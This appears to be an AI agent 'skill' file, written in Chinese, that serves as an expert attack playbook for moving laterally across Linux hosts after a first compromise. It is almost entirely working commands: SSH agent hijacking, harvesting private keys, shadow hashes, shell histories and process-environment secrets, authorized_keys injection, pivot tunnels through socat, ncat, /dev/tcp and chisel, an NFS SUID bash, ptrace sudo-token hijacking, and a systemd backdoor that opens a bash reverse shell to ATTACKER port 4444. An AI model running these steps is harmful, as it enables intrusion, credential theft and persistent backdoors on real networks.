---
name: linux-lateral-movement
description: >-
  Linux 横向移动——获初始访问后，经 SSH 劫持、凭证收集、内网穿透、D-Bus、sudo token 复用、共享文件系统跨主机时用。
category: system
layer: technique
tags: [technique, system, linux, lateral, movement]
---

# 技能：Linux 横向移动 —— 专家攻击剧本

> **加载判据**：专家级 Linux 横向移动技术。

## 1. SSH AGENT 劫持

### 1.1 查找 SSH Agent Socket

```bash
# 以 root 身份（或有权访问其他用户进程的用户）：
find /tmp -path "*/ssh-*" -name "agent.*" 2>/dev/null
# 或通过 /proc：
grep -r SSH_AUTH_SOCK /proc/*/environ 2>/dev/null | tr '\0' '\n'

# 典型路径：/tmp/ssh-XXXXXX/agent.PID
```

### 1.2 劫持 Agent 转发

```bash
# 将找到的 socket 设为我们的认证 agent
export SSH_AUTH_SOCK=/tmp/ssh-AbCdEf/agent.12345

# 列出 agent 中可用的密钥
ssh-add -l
# 如果出现密钥 → 我们就可以使用它们

# SSH 到该 agent 可认证的任何主机
ssh -o StrictHostKeyChecking=no user@internal-host

# agent 的所有者不会察觉 —— 我们正在使用其转发的 agent
```

### 1.3 持久化 Agent 监控

```bash
# 监控新的 SSH agent socket（等待管理员 SSH 登录）
inotifywait -m /tmp -e create 2>/dev/null | grep ssh-
# 或者轮询：
while true; do
    find /tmp -path "*/ssh-*" -name "agent.*" -newer /tmp/.marker 2>/dev/null
    touch /tmp/.marker
    sleep 5
done
```## 2. SSH 密钥收集

### 2.1 私钥位置

```bash
find / -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" -o -name "*.key" 2>/dev/null
# 还有：/etc/ssh/ssh_host_*_key（MITM）、/home/*/.ssh/id_*

# 查找无口令的密钥：
for key in $(find / -name "id_*" ! -name "*.pub" 2>/dev/null); do
    ssh-keygen -y -P "" -f "$key" > /dev/null 2>&1 && echo "NO PASSPHRASE: $key"
done
```

### 2.2 known_hosts 解析

```bash
# 哈希化的 known_hosts（常见默认）：
cat ~/.ssh/known_hosts
# 可能是哈希化的 —— 用 ssh-keygen 对照已知 IP 检查：
ssh-keygen -F 10.0.0.1 -f ~/.ssh/known_hosts

# 未哈希化的 known_hosts → 直接的 IP/主机名列表
awk '{print $1}' ~/.ssh/known_hosts | sort -u

# 从所有用户的 known_hosts 中提取所有主机名/IP
cat /home/*/.ssh/known_hosts /root/.ssh/known_hosts 2>/dev/null \
  | awk '{print $1}' | tr ',' '\n' | sort -u
```

### 2.3 authorized_keys 注入

```bash
# 生成攻击者密钥对（在攻击者机器上）
ssh-keygen -t ed25519 -f /tmp/pivot_key -N ""

# 注入公钥（在失陷主机上）
echo "ssh-ed25519 AAAA...attacker_pubkey..." >> /root/.ssh/authorized_keys
echo "ssh-ed25519 AAAA...attacker_pubkey..." >> /home/admin/.ssh/authorized_keys

# 用我们的密钥重新 SSH 登录
ssh -i /tmp/pivot_key root@target
```## 3. 凭据收集位置

### 3.1 系统凭据

| 位置 | 内容 | 命令 |
|---|---|---|
| `/etc/shadow` | 密码哈希 | `cat /etc/shadow`（root） |
| `/etc/passwd` | 用户列表，可能含哈希 | `cat /etc/passwd` |
| `.bash_history` | 命令历史（明文密码） | `cat /home/*/.bash_history` |
| `.mysql_history` | 含密码的 MySQL 命令 | `cat /home/*/.mysql_history` |
| `.psql_history` | PostgreSQL 命令 | `cat /home/*/.psql_history` |
| `.pgpass` | PostgreSQL 密码文件 | `cat /home/*/.pgpass` |
| `.my.cnf` | MySQL 凭据 | `cat /home/*/.my.cnf` |
| `.netrc` | FTP/HTTP 自动登录凭据 | `cat /home/*/.netrc` |
| `.git-credentials` | Git HTTPS 密码 | `cat /home/*/.git-credentials` |

### 3.2 环境与配置文件

```bash
# 当前进程的秘密
env | grep -iE "pass|key|secret|token|api|cred|auth"

# 所有进程的环境（root）：
for pid in /proc/[0-9]*; do
    cat $pid/environ 2>/dev/null | tr '\0' '\n' | grep -iE "pass|key|secret|token"
done

# 应用配置（常见凭据位置）：
find /var/www /opt /srv -name "wp-config.php" -o -name "settings.py" \
     -o -name "*.env" -o -name "database.yml" -o -name "docker-compose.yml" 2>/dev/null

# 钥匙串与秘密存储：
find / -name "*.keyring" -o -name ".vault-token" -o -path "*/.password-store/*.gpg" 2>/dev/null
```## 4. D-BUS 利用

### 4.1 枚举 D-Bus 服务

```bash
# 列出系统总线服务
dbus-send --system --dest=org.freedesktop.DBus \
  --type=method_call --print-reply \
  /org/freedesktop/DBus org.freedesktop.DBus.ListNames

# 列出会话总线服务
dbus-send --session --dest=org.freedesktop.DBus \
  --type=method_call --print-reply \
  /org/freedesktop/DBus org.freedesktop.DBus.ListNames

# 自省一个服务（查找可用方法）
dbus-send --system --dest=org.freedesktop.systemd1 \
  --type=method_call --print-reply \
  /org/freedesktop/systemd1 org.freedesktop.DBus.Introspectable.Introspect
```

### 4.2 通过 D-Bus 滥用 systemd 与 PolicyKit

```bash
# 通过 D-Bus 启动服务（如果策略允许）：
dbus-send --system --dest=org.freedesktop.systemd1 \
  --type=method_call --print-reply /org/freedesktop/systemd1 \
  org.freedesktop.systemd1.Manager.StartUnit \
  string:"malicious.service" string:"replace"

# 无需认证即可用的 polkit 动作：
pkaction --verbose 2>/dev/null | grep -B5 "implicit active: yes"
```## 5. 内部网络跳板

### 5.1 SSH 隧道

```bash
# 本地端口转发：通过 localhost:3306 访问 INTERNAL_HOST:3306
ssh -L 3306:INTERNAL_HOST:3306 pivot@compromised-host

# 远程端口转发：将攻击者服务暴露到内部网络
ssh -R 8080:ATTACKER:8080 pivot@compromised-host

# 动态 SOCKS 代理：通过跳板路由所有流量
ssh -D 1080 pivot@compromised-host
# 然后：proxychains nmap -sT INTERNAL_RANGE

# SSH over SSH（多跳）：
ssh -J user1@hop1,user2@hop2 target@final-host
```

### 5.2 没有 SSH 时 —— 替代隧道

```bash
# socat 端口转发
socat TCP-LISTEN:8080,fork TCP:INTERNAL_HOST:80 &

# ncat 中继
ncat -l -p 8080 --sh-exec "ncat INTERNAL_HOST 80"

# /dev/tcp（Bash 内置，无需工具）
exec 3<>/dev/tcp/INTERNAL_HOST/80
echo -e "GET / HTTP/1.0\r\nHost: INTERNAL_HOST\r\n\r\n" >&3
cat <&3

# chisel（基于 HTTP 的 SOCKS 代理）
# 攻击者端：chisel server -p 8080 --reverse
# 目标端：  chisel client ATTACKER:8080 R:socks
```

### 5.3 从失陷主机进行网络发现

```bash
ss -tlnp && ss -tnp                  # 监听与已建立的连接
arp -a && ip neigh                    # 已知的相邻主机
cat /etc/resolv.conf                  # DNS 服务器
dig axfr internal.domain @dns 2>/dev/null   # 区域传送

# 子网扫描（纯 bash，无需工具）：
for i in $(seq 1 254); do ping -c1 -W1 10.0.0.$i &>/dev/null && echo "ALIVE: 10.0.0.$i" & done; wait

# 通过 /dev/tcp 进行端口扫描：
for port in 22 80 443 3306 5432 6379 8080; do
    (echo >/dev/tcp/10.0.0.1/$port) 2>/dev/null && echo "OPEN: $port"
done
```## 6. 共享文件系统利用

### 6.1 NFS 挂载

```bash
# 发现 NFS 共享
showmount -e FILESERVER_IP 2>/dev/null

# 检查 no_root_squash（root 映射为 root）
mount -t nfs FILESERVER_IP:/share /mnt/nfs
# 如果存在 no_root_squash：创建对其他主机可见的 SUID 二进制文件

# 所有主机挂载同一共享 → SUID 二进制 = 所有主机上的 root
cp /bin/bash /mnt/nfs/bash && chmod +s /mnt/nfs/bash
```

### 6.2 SMB/CIFS 共享

```bash
# 枚举共享
smbclient -L //FILESERVER_IP/ -N 2>/dev/null      # 空会话
smbclient -L //FILESERVER_IP/ -U 'user%password'

# 挂载并搜索凭据
mount -t cifs //FILESERVER_IP/share /mnt/smb -o username=user,password=pass
find /mnt/smb -name "*.conf" -o -name "*.cfg" -o -name "*.kdbx" \
     -o -name "*.xlsx" -o -name "*.docx" 2>/dev/null
```## 7. SUDO TOKEN 复用（基于 ptrace）

```bash
# 如果另一个用户有活动的 sudo 会话（时间戳未过期）：
# 并且我们可以 ptrace 其进程（同一 UID 或 root）

# 检查 sudo 时间戳文件：
ls -la /var/run/sudo/ts/ 2>/dev/null
ls -la /var/db/sudo/ 2>/dev/null
# 此处的文件意味着存在活动的 sudo token

# 基于 ptrace 的劫持：
# 附加到用户的 shell 进程
# 注入：sudo /bin/bash
# 注入的 sudo 继承有效时间戳 → 无需密码

# 自动化工具：sudo_inject
# https://github.com/nongiach/sudo_inject
# 向具有有效 sudo token 的进程注入
```## 8. SYSTEMD 服务操纵

```bash
# 查找可写的 unit 文件：
find /etc/systemd /usr/lib/systemd -writable -name "*.service" 2>/dev/null

# 注入现有服务（添加 ExecStartPre=）：
# 或创建新服务：/etc/systemd/system/backdoor.service
# [Service] Type=oneshot ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
systemctl daemon-reload && systemctl enable --now backdoor.service
```## 9. 横向移动决策树

```
失陷主机 —— 下一步往哪里移动？
│
├── 有 SSH 凭据？
│   ├── 找到私钥？→ 在所有 known_hosts 目标上尝试（§2）
│   ├── SSH agent 在运行？→ 劫持 socket（§1）
│   ├── 历史/配置中有密码？→ 跨主机喷洒（§3）
│   └── 其他主机上 authorized_keys 可写？→ 注入密钥（§2.3）
│
├── 发现了网络服务？
│   ├── 内部 Web 应用？→ 隧道 + 攻击（§5.1）
│   ├── 数据库（3306/5432/6379）？→ 检查已收集的凭据（§3）
│   ├── SMB/NFS 共享？→ 挂载 + 搜索凭据/SUID（§6）
│   └── Kubernetes API（6443）？→ 加载 kubernetes-pentesting 技能
│
├── 能到达其他主机？
│   ├── 直接 SSH？→ 使用密钥/密码
│   ├── 有防火墙？→ SSH 隧道或 chisel（§5）
│   └── 无工具？→ /dev/tcp + bash（§5.2）
│
├── 当前主机是 root？
│   ├── 读取 /etc/shadow → 破解哈希 → 密码复用（§3）
│   ├── 转储 /proc/*/environ → 查找服务凭据（§3.2）
│   ├── 劫持 sudo token → 搭便车管理员会话（§7）
│   └── 修改 systemd 服务 → 后门（§8）
│
├── 有 D-Bus 服务？
│   ├── 暴露了特权服务？→ 方法调用滥用（§4）
│   └── 无需认证的 polkit 动作？→ 特权动作（§4.3）
│
└── 没有明显路径？
    ├── ARP 扫描 + 端口扫描内部网络（§5.3）
    ├── 被动凭据嗅探（如有 cap_net_raw）
    ├── 等待管理员 SSH → agent 劫持（§1.3）
    └── 检查云元数据（169.254.169.254）
```
